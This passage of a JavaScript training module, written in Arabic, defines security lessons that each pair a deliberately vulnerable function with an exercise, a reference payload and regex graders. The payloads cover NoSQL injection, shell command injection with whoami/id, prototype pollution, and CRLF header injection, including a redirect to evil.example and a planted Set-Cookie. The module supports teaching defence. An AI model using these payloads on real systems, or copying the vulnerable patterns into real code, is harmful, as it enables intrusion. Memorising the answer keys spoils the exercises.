'payload = { username: "admin", password: { "$gt": "" } };',
[RE('\\$gt','','يستخدم عامل $gt'), RE('password','','يستهدف حقل password')]),

RL(33,"حقن NoSQL عبر كائن بدل نص متوقَّع",
"جوهر معظم حقن NoSQL هو ببساطة: النظام يتوقع نصًا لكنه يستقبل ويثق بكائن (object) بدلًا منه دون تحقق من النوع أولًا — وهذا الفرق البرمجي البسيط هو الثغرة كلها.",
"التحقق من typeof القيمة قبل استخدامها في أي استعلام هو أبسط وأهم دفاع ضد كل أشكال حقن NoSQL دفعة واحدة.",
`function checkType(value) {
  return typeof value === "string" ? "SAFE: treated as literal string" : "VULNERABLE: object passed where string expected";
}`,
"اكتب payload ككائن (وليس نصًا) بأي محتوى، لإثبات أن الدالة checkType ستُصنّفه كـ 'VULNERABLE' لأنه ليس نصًا.",
`// اكتب payload ككائن وليس نصًا
let payload = "";
`,
'payload = { "$ne": null };',
[RE('payload\\s*=\\s*\\{','','payload تم تعيينه ككائن وليس نصًا')]),

RL(34,"حقن NoSQL عبر $where (تنفيذ كود)",
"عامل $where في MongoDB (في إصدارات وإعدادات معينة) يسمح بتمرير تعبير جافاسكريبت كامل يُنفَّذ فعليًا أثناء الاستعلام — وهذا يحوّل حقن NoSQL إلى حقن كود كامل الخطورة.",
"معظم الأنظمة الحديثة تُعطّل $where افتراضيًا أو تقيّده بشدة تحديدًا بسبب هذا الخطر الجسيم على تنفيذ الكود.",
`function buildWhereQuery(condition) {
  return { "$where": condition }; // محاكاة تمرير تعبير JS كامل للاستعلام
}`,
"اكتب payload كنص تعبير جافاسكريبت يُعيد true دائمًا بغض النظر عن أي بيانات.",
`// اكتب تعبير جافاسكريبت يُعيد true دائمًا
let payload = "";
`,
"payload = \"return true\";",
[RE('return\\s+true','','يُعيد true دائمًا')]),

RL(35,"حقن NoSQL بدمج عدة عوامل معًا",
"يمكن للمهاجم دمج أكثر من عامل NoSQL في نفس الحقن لزيادة احتمالية النجاح ضد أنظمة تصفية جزئية، تمامًا كما تُدمَج تقنيات XSS المتعددة أحيانًا.",
"$or يسمح بدمج شرطين بديلين معًا؛ إن نجح أي منهما يتحقق الشرط الكلي، مما يضاعف فرص تجاوز فلتر جزئي.",
`function buildComplexQuery(userInput) {
  return { "$or": [ {password: userInput}, {password: {"$exists": true}} ] };
}`,
"اكتب payload ككائن يحتوي على $or يجمع بين {password: {$ne: null}} و{username: {$ne: null}} معًا.",
`// اكتب كائن $or يجمع شرطين
let payload = {};
`,
'payload = { "$or": [ { password: { "$ne": null } }, { username: { "$ne": null } } ] };',
[RE('\\$or','','يستخدم عامل $or'), RE('\\$ne','','يستخدم $ne داخل الشروط')]),

RL(36,"حقن أوامر أساسي بفاصلة منقوطة",
"عندما يبني تطبيق أمر نظام تشغيل (Shell Command) بدمج مدخل مستخدم مباشرة، يمكن للفاصلة المنقوطة ; فصل الأمر الأصلي عن أمر إضافي خبيث يُنفَّذ بالتتابع.",
"حقن الأوامر من أخطر أنواع الحقن على الإطلاق، لأنه يمنح المهاجم تنفيذ أوامر على نظام التشغيل نفسه، وليس فقط داخل قاعدة بيانات أو صفحة ويب.",
`function buildPingCommand(host) {
  // محاكاة: ping -c 1 HOST
  return \`ping -c 1 \${host}\`;
}`,
"اكتب payload لعنوان host يضيف أمرًا إضافيًا 'whoami' بعد فاصلة منقوطة ;.",
`// أضف ; ثم أمرًا إضافيًا مثل whoami
let payload = "";
`,
"payload = \"127.0.0.1; whoami\";",
[RE(';\\s*\\S+','','يستخدم فاصلة منقوطة متبوعة بأمر إضافي')]),

RL(37,"حقن أوامر بعامل && للتسلسل الشرطي",
"&& يُنفّذ الأمر الثاني فقط إذا نجح الأمر الأول؛ هذا بديل شائع آخر للفاصلة المنقوطة لتسلسل الأوامر في بيئات Linux/macOS.",
"استخدام && بدل ; قد يتجاوز فلاتر بسيطة تحظر الفاصلة المنقوطة تحديدًا لكنها تنسى فحص عوامل التسلسل الأخرى.",
`function buildLsCommand(dir) {
  return \`ls \${dir}\`;
}`,
"اكتب payload لمسار dir يضيف أمرًا إضافيًا (محاكاة تعليمية) بعد &&.",
`// أضف && ثم أمرًا إضافيًا
let payload = "";
`,
"payload = \"/tmp && whoami\";",
[RE('&&\\s*\\S+','','يستخدم && متبوعًا بأمر إضافي')]),

RL(38,"حقن أوامر عبر استبدال الأوامر",
"$(command) في Shell تُنفّذ الأمر الداخلي أولًا وتستبدله بناتجه؛ يمكن حقن هذا داخل مدخل يبدو كنص عادي دون فواصل واضحة.",
"هذه التقنية أخطر لأنها لا تحتاج فاصلًا واضحًا مثل ; أو &&، مما يجعلها أصعب اكتشافًا بفلتر بسيط يبحث عن رموز تسلسل معروفة فقط.",
`function buildEchoCommand(name) {
  return \`echo Hello \${name}\`;
}`,
"اكتب payload لاسم يحتوي أمرًا مضمَّنًا عبر $() ينفّذ whoami داخل السياق نفسه.",
`// استخدم $() لتضمين أمر آخر داخل النص
let payload = "";
`,
'payload = "$(whoami)";',
[RE('\\$\\(','','يستخدم استبدال الأوامر $()')]),

RL(39,"حقن أوامر بعامل الأنبوب |",
"عامل الأنبوب | يمرر ناتج الأمر الأول كمدخل للأمر الثاني؛ يمكن استخدامه لتشغيل أمر إضافي كليًا مستقل عن الأمر الأصلي في نفس السطر المحقون.",
"بعض الفلاتر الساذجة تحظر ; و&& فقط وتنسى تمامًا | كطريقة إضافية لتسلسل الأوامر — تمامًا كأخطاء الفلاتر السطحية في XSS.",
`function buildGrepCommand(pattern) {
  return \`cat file.txt | grep \${pattern}\`;
}`,
"اكتب payload يستخدم | لإضافة أمر إضافي بعد النمط الأصلي.",
`// أضف | ثم أمرًا إضافيًا
let payload = "";
`,
"payload = \"root | id\";",
[RE('\\|\\s*\\S+','','يستخدم أنبوب متبوعًا بأمر إضافي')]),

RL(40,"تجاوز فلتر يحظر الفاصلة المنقوطة فقط",
"فلتر يحذف الفاصلة المنقوطة ; فقط لا يحمي من عوامل التسلسل الأخرى (&&, |, $()) — درس عملي في أهمية القائمة البيضاء بدل السوداء.",
"القوائم السوداء تفشل دائمًا تقريبًا أمام مهاجم مصمم، بينما القوائم البيضاء أكثر أمانًا بكثير كما سترى في وحدة الفريق الأزرق.",
`function filterSemicolon(input) {
  return input.replace(/;/g, ""); // يحذف الفاصلة المنقوطة فقط
}`,
"اكتب payload خالٍ تمامًا من الفاصلة المنقوطة ; لكنه يستخدم && لتشغيل أمر إضافي.",
`// اكتب payload بدون ; يستخدم && بدلًا منها
let payload = "";
`,
"payload = \"127.0.0.1 && whoami\";",
[RE('&&','','يستخدم && كبديل عن الفاصلة المنقوطة')]),

RL(41,"تسميم النموذج الأولي: الأساسيات",
"كل كائن في جافاسكريبت يرث خصائصه من Object.prototype؛ إن سمح تطبيق بدمج عميق (deepMerge) لكائن مُحلَّل عبر JSON.parse دون تصفية مفتاح __proto__، يمكن للمهاجم تعديل Object.prototype والتأثير على كل الكائنات في البرنامج.",
"هذه الثغرة خاصة بلغات مثل جافاسكريبت التي تستخدم نظام وراثة نموذجي (Prototype-based)، وتتطلب تحليل JSON (كي يكون __proto__ مفتاحًا حقيقيًا) مع دمج عميق (recursive merge).",
`function deepMerge(target, source) {
  for (const key in source) {
    if (typeof source[key] === "object" && source[key] !== null) {
      if (!target[key]) target[key] = {};
      deepMerge(target[key], source[key]); // بدون أي فحص لمفتاح __proto__
    } else {
      target[key] = source[key];
    }
  }
  return target;
}`,
"اكتب payload مُحلَّلًا عبر JSON.parse يحتوي مفتاح __proto__ وبداخله isAdmin:true، ثم مرّره لـdeepMerge({}, payload).",
`function deepMerge(target, source) {
  for (const key in source) {
    if (typeof source[key] === "object" && source[key] !== null) {
      if (!target[key]) target[key] = {};
      deepMerge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}
// اكتب payload عبر JSON.parse يحتوي __proto__ ثم استدعِ deepMerge
let payload = {};
`,
'payload = JSON.parse(\'{"__proto__": {"isAdmin": true}}\');\ndeepMerge({}, payload);\nconsole.log(({}).isAdmin);',
[RE('__proto__','','يستخدم مفتاح __proto__'), RE('JSON\\.parse','','استخدام JSON.parse لبناء مفتاح __proto__ فعلي'), RE('deepMerge\\(','','استدعاء دالة الدمج العميق غير الآمنة')]),

RL(42,"إثبات أثر التسميم على كائن جديد بالكامل",
"الأثر الحقيقي المخيف لتسميم النموذج الأولي هو أن كائنًا جديدًا تمامًا لم يتفاعل معه المهاجم إطلاقًا يظهر عليه فجأة الخاصية المُسمَّمة، لأن كل الكائنات ترث من نفس Object.prototype.",
"هذا يعني أن التسميم قد يؤثر على منطق أمني في جزء كامل آخر من التطبيق لم يكن له أي علاقة مباشرة بنقطة الحقن الأصلية.",
`function deepMerge(target, source) {
  for (const key in source) {
    if (typeof source[key] === "object" && source[key] !== null) {
      if (!target[key]) target[key] = {};
      deepMerge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}
function pollute() {
  const evil = JSON.parse('{"__proto__": {"polluted": true}}');
  deepMerge({}, evil);
}
pollute();`,
"بعد استدعاء pollute()، أنشئ كائنًا جديدًا فارغًا تمامًا باسم freshObject، ثم اطبع freshObject.polluted لإثبات أنه أصبح true.",
`function deepMerge(target, source) {
  for (const key in source) {
    if (typeof source[key] === "object" && source[key] !== null) {
      if (!target[key]) target[key] = {};
      deepMerge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}
function pollute() {
  const evil = JSON.parse('{"__proto__": {"polluted": true}}');
  deepMerge({}, evil);
}
pollute();
// أنشئ كائنًا جديدًا فارغًا واطبع خاصية polluted فيه
`,
'const freshObject = {};\nconsole.log(freshObject.polluted);',
[RE('const\\s+freshObject\\s*=\\s*\\{\\}','','إنشاء كائن جديد فارغ تمامًا'), RE('freshObject\\.polluted','','قراءة الخاصية المُسمَّمة من كائن جديد')]),

RL(43,"تسميم عبر constructor.prototype",
"مسار بديل للوصول لنفس النموذج الأولي هو عبر obj.constructor.prototype بدل __proto__ مباشرة — طريقة بديلة قد تتجاوز فلاتر تحظر السلسلة النصية '__proto__' حرفيًا فقط.",
"معرفة عدة مسارات للوصول لنفس الهدف أساسية لفهم لماذا تفشل الفلاتر الجزئية غالبًا.",
`function accessViaConstructor(obj) {
  return obj.constructor.prototype;
}`,
"استخدم ({}).constructor.prototype.polluted = true لتسميم Object.prototype عبر هذا المسار البديل.",
`// استخدم constructor.prototype بدل __proto__ مباشرة
let payload = "";
`,
'payload = "({}).constructor.prototype.polluted = true;";',
[RE('constructor\\.prototype','','استخدام المسار البديل عبر constructor.prototype')]),

RL(44,"تجاوز فلتر يحظر مفتاح __proto__ حرفيًا",
"فلتر يرفض المفاتيح النصية '__proto__' فقط يمكن تجاوزه أحيانًا باستخدام JSON.parse مع دمج عميق (deepMerge) لبناء الكائن وتسميم Object.prototype فعليًا.",
"هذا يوضح أن التحقق النصي السطحي غير كافٍ أبدًا؛ يجب التحقق من البنية الفعلية للكائن الناتج بعد أي عملية تحليل أو دمج.",
`function filterProtoString(input) {
  return input.includes("__proto__"); // فحص نصي سطحي فقط
}
function deepMerge(target, source) {
  for (const key in source) {
    if (typeof source[key] === "object" && source[key] !== null) {
      if (!target[key]) target[key] = {};
      deepMerge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}
function safeMerge(target, source) {
  const sourceObj = JSON.parse(source);
  return deepMerge(target, sourceObj);
}`,
"اكتب payload كنص JSON (وليس كائنًا مباشرًا) يحتوي المفتاح __proto__، ليُمرَّر لدالة safeMerge عبر JSON.parse.",
`function deepMerge(target, source) {
  for (const key in source) {
    if (typeof source[key] === "object" && source[key] !== null) {
      if (!target[key]) target[key] = {};
      deepMerge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}
function safeMerge(target, source) {
  const sourceObj = JSON.parse(source);
  return deepMerge(target, sourceObj);
}
// اكتب payload كنص JSON يحتوي __proto__
let payload = "";
`,
'payload = \'{"__proto__": {"isAdmin": true}}\';\nsafeMerge({}, payload);\nconsole.log(({}).isAdmin);',
[RE('__proto__','','يحتوي مفتاح __proto__ داخل نص JSON'), RE('safeMerge\\(','','استدعاء safeMerge')]),

RL(45,"تسميم متسلسل عبر دمج متداخل",
"عند دمج كائنات متداخلة (Deep Merge) بشكل عودي دون فحص في كل مستوى، يمكن حقن __proto__ في أي عمق داخل الكائن المصدر وليس فقط في المستوى الأول.",
"دوال الدمج العميق الشائعة في مكتبات كثيرة كانت ولا تزال مصدر ثغرات تسميم نموذج أولي حقيقية وموثقة في مكتبات جافاسكريبت مشهورة.",
`function deepMerge(target, source) {
  for (const key in source) {
    if (typeof source[key] === "object" && source[key] !== null) {
      target[key] = target[key] || {};
      deepMerge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}`,
"اكتب payload بكائن متداخل: {settings: {__proto__: {isAdmin: true}}}، بحيث يكون الحقن في مستوى ثانٍ وليس الأول مباشرة.",
`function deepMerge(target, source) {
  for (const key in source) {
    if (typeof source[key] === "object" && source[key] !== null) {
      target[key] = target[key] || {};
      deepMerge(target[key], source[key]);
    } else { target[key] = source[key]; }
  }
  return target;
}
// اكتب payload بكائن متداخل يحتوي __proto__ في المستوى الثاني
let payload = {};
`,
'payload = { settings: { "__proto__": { isAdmin: true } } };\ndeepMerge({}, payload);',
[RE('settings','','يستخدم مستوى تداخل وسيط'), RE('__proto__','','يحتوي __proto__ داخل التداخل')]),

RL(46,"حقن CRLF أساسي في قيمة ترويسة",
"رمزا \\r\\n يفصلان ترويسات HTTP عن بعضها؛ إن أُدرِج مدخل مستخدم في قيمة ترويسة دون تصفية، يمكن حقن \\r\\n لإنهاء الترويسة الحالية وبدء أخرى جديدة كاملة.",
"CRLF Injection قد يؤدي لتقسيم الاستجابة أو حتى حقن ترويسات كاملة إضافية يتحكم بها المهاجم بالكامل.",
`function buildHeader(userValue) {
  // محاكاة: X-Custom-Header: USER_VALUE
  return \`X-Custom-Header: \${userValue}\`;
}`,
"اكتب payload يحتوي \\r\\n متبوعًا بترويسة جديدة X-Injected: true.",
`// استخدم \\r\\n لإضافة ترويسة جديدة
let payload = "";
`,
'payload = "value\\r\\nX-Injected: true";',
[RE('\\\\r\\\\n','','يستخدم \\r\\n داخل النص'), RE('X-Injected','','يضيف ترويسة جديدة')]),

RL(47,"حقن ترويسة إضافية كاملة عبر CRLF",
"بمجرد التحكم بإدراج \\r\\n، يمكن للمهاجم إضافة أي ترويسة HTTP إضافية بالكامل يريدها، مثل تغيير سياسات التخزين المؤقت أو حتى إعادة توجيه خبيثة.",
"هذا يوضح أن حقن CRLF ليس مجرد 'تشويش نص' بل قد يمنح المهاجم تحكمًا حقيقيًا في سلوك المتصفح والخادم الوسيط بينهما.",
`function buildResponseHeaders(userAgent) {
  return \`User-Agent-Echo: \${userAgent}\`;
}`,
"اكتب payload يضيف عبر \\r\\n ترويسة Location جديدة تُعيد التوجيه لموقع خبيث محاكى.",
`// أضف ترويسة Location جديدة عبر \\r\\n
let payload = "";
`,
'payload = "value\\r\\nLocation: http://evil.example";',
[RE('\\\\r\\\\n','','يستخدم \\r\\n'), RE('Location:','','يضيف ترويسة Location جديدة')]),

RL(48,"تقسيم الاستجابة (Response Splitting) مفهوميًا",
"إن استُخدم CRLF مرتين متتاليتين، فهذا يُنهي كل الترويسات ويبدأ جسم استجابة HTTP جديد بالكامل — مما يسمح للمهاجم بصياغة صفحة HTML كاملة يتحكم بها ضمن استجابة الخادم الأصلي.",
"هذا التأثير المتقدم هو السبب في اعتبار CRLF Injection من الثغرات عالية الخطورة رغم بساطتها الظاهرية.",
`function buildRawResponse(userValue) {
  return \`Header: \${userValue}\`;
}`,
"اكتب payload يستخدم \\r\\n\\r\\n (مرتين) متبوعًا بمحتوى HTML كامل يمثّل جسم استجابة مزوّرة.",
`// استخدم \\r\\n\\r\\n مرتين ثم محتوى HTML كامل
let payload = "";
`,
'payload = "value\\r\\n\\r\\n<html><body>Fake Page</body></html>";',
[RE('\\\\r\\\\n\\\\r\\\\n','','يستخدم CRLF مرتين لإنهاء الترويسات'), RE('<html>','','يضيف جسم استجابة HTML جديد')]),

RL(49,"حقن Set-Cookie عبر CRLF",
"يمكن استخدام نفس تقنية CRLF لحقن ترويسة Set-Cookie جديدة بالكامل، مما قد يسمح للمهاجم بزرع كوكي خبيث في متصفح الضحية (تثبيت جلسة - Session Fixation).",
"زرع كوكي عبر ترويسة محقونة يمكن استغلاله لاحقًا في هجمات تثبيت الجلسة، حيث يعرف المهاجم مسبقًا قيمة الجلسة التي سيستخدمها الضحية.",
`function buildCustomCookie(userValue) {
  return \`X-Data: \${userValue}\`;
}`,
"اكتب payload يضيف عبر \\r\\n ترويسة Set-Cookie جديدة.",
`// أضف ترويسة Set-Cookie جديدة عبر \\r\\n
let payload = "";
`,
'payload = "value\\r\\nSet-Cookie: session=attackercontrolled";',
[RE('\\\\r\\\\n','','يستخدم \\r\\n'), RE('Set-Cookie:','','يضيف ترويسة Set-Cookie جديدة')]),

RL(50,"تجاوز فلتر يحظر \\r\\n الحرفية باستخدام الترميز",
"فلتر يحذف رمزي \\r و\\n الحرفيين فقط قد يفوته المتغيرات المُرمَّزة بصيغة URL: %0d (يمثل \\r) و%0a (يمثل \\n)، والتي قد يفك الخادم أو المتصفح ترميزها لاحقًا فتعمل بنفس التأثير.",
"هذا مثال آخر يوضح أن فلاتر البحث عن نص حرفي محدد تفشل عمليًا أمام أشكال ترميز بديلة للقيمة الخطرة نفسها.",
`function filterCRLF(input) {
  return input.replace(/[\\r\\n]/g, ""); // يحذف \\r و\\n الحرفيين فقط
}`,
"اكتب payload يستخدم %0d%0a بدل الرمزين الحرفيين مباشرة، متبوعًا بترويسة X-Injected.",
`// استخدم %0d%0a بدل \\r\\n الحرفية
let payload = "";
`,
'payload = "value%0d%0aX-Injected: true";',
[RE('%0[dD]%0[aA]','','يستخدم الترميز %0d%0a'), RE('X-Injected','','يضيف ترويسة جديدة')]),

];

export { RED_CATEGORIES, redCategoryOf, RED_LESSONS };
